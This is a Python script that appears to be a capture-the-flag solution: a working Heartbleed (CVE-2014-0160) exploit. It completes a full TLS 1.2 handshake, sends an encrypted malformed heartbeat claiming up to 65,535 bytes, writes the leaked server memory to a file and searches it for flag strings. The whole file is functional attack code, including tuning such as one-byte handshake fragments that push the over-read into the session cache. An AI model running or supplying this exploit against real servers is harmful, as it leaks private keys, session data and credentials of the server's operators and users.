#!/usr/bin/env python3
"""Heartbleed (CVE-2014-0160) over a fully established TLS 1.2 session.

Some servers ignore/kill plaintext heartbeats sent mid-handshake, so this
completes a real TLS 1.2 handshake (RSA key exchange, AES256-GCM-SHA384 or AES256-CBC-SHA) and
sends the malformed heartbeat as an encrypted record.
"""
import argparse, hashlib, hmac, os, re, socket, struct
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

VER = b'\x03\x03'
CBC = 0x0035  # TLS_RSA_WITH_AES_256_CBC_SHA   (MAC + padding end up in the record buffer)
GCM = 0x009d  # TLS_RSA_WITH_AES_256_GCM_SHA384 (plaintext only, nothing extra)
CIPHER = GCM
HASH = hashlib.sha384
FRAG = 1  # handshake fragment size


def prf(secret, label, seed, n):
    seed = label + seed
    out, a = b'', seed
    while len(out) < n:
        a = hmac.new(secret, a, HASH).digest()
        out += hmac.new(secret, a + seed, HASH).digest()
    return out[:n]


def recvn(s, n):
    buf = b''
    while len(buf) < n:
        d = s.recv(n - len(buf))
        if not d:
            raise EOFError('connection closed')
        buf += d
    return buf


def recv_record(s):
    typ, ver, ln = struct.unpack('>BHH', recvn(s, 5))
    return typ, recvn(s, ln)


class Conn:
    def __init__(self, sock):
        self.s = sock
        self.hs = b''           # handshake transcript
        self.hsbuf = b''        # unparsed handshake bytes
        self.wseq = self.rseq = 0
        self.wenc = self.renc = False

    def send(self, typ, data):
        if self.wenc:
            data = self.encrypt(typ, data)
        self.s.sendall(bytes([typ]) + VER + struct.pack('>H', len(data)) + data)

    def recv(self):
        typ, data = recv_record(self.s)
        if self.renc:
            data = self.decrypt(typ, data)
        return typ, data

    def mac(self, key, seq, typ, data):
        return hmac.new(key, struct.pack('>QB', seq, typ) + VER + struct.pack('>H', len(data)) + data,
                        hashlib.sha1).digest()

    def aad(self, seq, typ, n):
        return struct.pack('>QB', seq, typ) + VER + struct.pack('>H', n)

    def encrypt(self, typ, data):
        if CIPHER == GCM:
            explicit = struct.pack('>Q', self.wseq)
            ct = AESGCM(self.ckey).encrypt(self.civ + explicit, data, self.aad(self.wseq, typ, len(data)))
            self.wseq += 1
            return explicit + ct
        m = self.mac(self.cmac, self.wseq, typ, data)
        self.wseq += 1
        pt = data + m
        pad = 15 - len(pt) % 16
        pt += bytes([pad]) * (pad + 1)
        iv = os.urandom(16)
        e = Cipher(algorithms.AES(self.ckey), modes.CBC(iv)).encryptor()
        return iv + e.update(pt) + e.finalize()

    def decrypt(self, typ, data):
        if CIPHER == GCM:
            pt = AESGCM(self.skey).decrypt(self.siv + data[:8], data[8:], self.aad(self.rseq, typ, len(data) - 24))
            self.rseq += 1
            return pt
        iv, ct = data[:16], data[16:]
        d = Cipher(algorithms.AES(self.skey), modes.CBC(iv)).decryptor()
        pt = d.update(ct) + d.finalize()
        pt = pt[:-(pt[-1] + 1)]
        self.rseq += 1
        return pt[:-20]  # strip MAC (not verified)

    def handshake_msgs(self):
        """Yield handshake messages (type, body) from incoming records."""
        while True:
            while len(self.hsbuf) >= 4:
                ln = int.from_bytes(self.hsbuf[1:4], 'big')
                if len(self.hsbuf) < 4 + ln:
                    break
                msg, self.hsbuf = self.hsbuf[:4 + ln], self.hsbuf[4 + ln:]
                self.hs += msg
                yield msg[0], msg[4:]
            typ, data = self.recv()
            if typ == 21:
                raise RuntimeError('alert: ' + data.hex())
            if typ == 22:
                self.hsbuf += data
            elif typ == 20:
                yield 'ccs', data

    def send_hs(self, htype, body):
        msg = bytes([htype]) + len(body).to_bytes(3, 'big') + body
        self.hs += msg
        # Fragment handshake messages into tiny (1-2 byte) records. With bigger
        # records the server resets on any heartbeat reply >= 128 bytes; with
        # tiny ones the over-read reaches the server's session cache (and flag).
        for i in range(0, len(msg), FRAG):
            self.send(22, msg[i:i + FRAG])


def handshake(c):
    crand = os.urandom(32)
    exts = b'\x00\x0f\x00\x01\x01'                                 # heartbeat, peer_allowed_to_send
    exts += b'\x00\x0d\x00\x06\x00\x04\x04\x01\x05\x01'             # sig algs: rsa_pkcs1_sha256/384
    exts += b'\xff\x01\x00\x01\x00'                                 # renegotiation_info
    body = VER + crand + b'\x00' + struct.pack('>HH', 2, CIPHER) + b'\x01\x00'
    body += struct.pack('>H', len(exts)) + exts
    c.send_hs(1, body)

    srand = cert = None
    msgs = c.handshake_msgs()
    for t, b in msgs:
        if t == 2:
            srand = b[2:34]
            if 0x000f.to_bytes(2, 'big') + b'\x00\x01' not in b[34:]:
                print('[!] server hello has no heartbeat extension')
        elif t == 11:
            l1 = int.from_bytes(b[3:6], 'big')
            cert = x509.load_der_x509_certificate(b[6:6 + l1])
        elif t == 14:
            break

    pms = VER + os.urandom(46)
    enc = cert.public_key().encrypt(pms, padding.PKCS1v15())
    c.send_hs(16, struct.pack('>H', len(enc)) + enc)

    ms = prf(pms, b'master secret', crand + srand, 48)
    if CIPHER == GCM:
        kb = prf(ms, b'key expansion', srand + crand, 32 * 2 + 4 * 2)
        c.ckey, c.skey, c.civ, c.siv = kb[:32], kb[32:64], kb[64:68], kb[68:72]
    else:
        kb = prf(ms, b'key expansion', srand + crand, 20 * 2 + 32 * 2)
        c.cmac, c.smac, c.ckey, c.skey = kb[:20], kb[20:40], kb[40:72], kb[72:104]

    c.send(20, b'\x01')
    c.wenc = True
    vd = prf(ms, b'client finished', HASH(c.hs).digest(), 12)
    c.send_hs(20, vd)

    for t, b in msgs:
        if t == 'ccs':
            c.renc = True
        elif t == 20:
            return


def bleed(host, port, length, pad=0):
    c = Conn(socket.create_connection((host, port), timeout=10))
    handshake(c)
    # heartbeat_request + claimed payload length, no real payload; the server
    # doesn't enforce the RFC's 16 bytes of padding either, so the record is tiny
    c.send(24, b'\x01' + struct.pack('>H', length) + b'\x00' * pad)
    out = b''
    try:
        while True:
            typ, data = c.recv()
            if typ == 24:
                out += data  # large responses arrive split over several records
                if len(out) >= 3 + length + 16:
                    break
            if typ == 21:
                print('[!] alert', data.hex())
                break
    except (EOFError, socket.timeout, ConnectionError) as e:
        print('[!]', e)
    c.s.close()
    return out


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument('host')
    ap.add_argument('-p', '--port', type=int, default=443)
    ap.add_argument('-n', '--num', type=int, default=1, help='number of heartbeats')
    ap.add_argument('-l', '--length', type=lambda x: int(x, 0), default=0xffff,
                    help='claimed payload length (default 0xffff; 0x4000 stays inside the zeroed read buffer)')
    ap.add_argument('-f', '--file', default='dump.bin')
    ap.add_argument('--pad', type=int, default=0, help='padding bytes in the request (default 0)')
    ap.add_argument('--frag', type=int, default=1, help='handshake fragment size (default 1; must be <= 2 for big leaks)')
    ap.add_argument('--cbc', action='store_true', help='use AES256-CBC-SHA instead of AES256-GCM-SHA384')
    args = ap.parse_args()
    global CIPHER, HASH, FRAG
    FRAG = args.frag
    if args.cbc:
        CIPHER, HASH = CBC, hashlib.sha256
    with open(args.file, 'ab') as f:
        for i in range(args.num):
            data = bleed(args.host, args.port, args.length, args.pad)
            print(f'[+] heartbeat {i}: got {len(data)} bytes')
            f.write(data)
            for flag in set(re.findall(rb'cns\{[^}]*\}', data)):
                print('[*] FLAG:', flag.decode(errors='replace'))


if __name__ == '__main__':
    main()
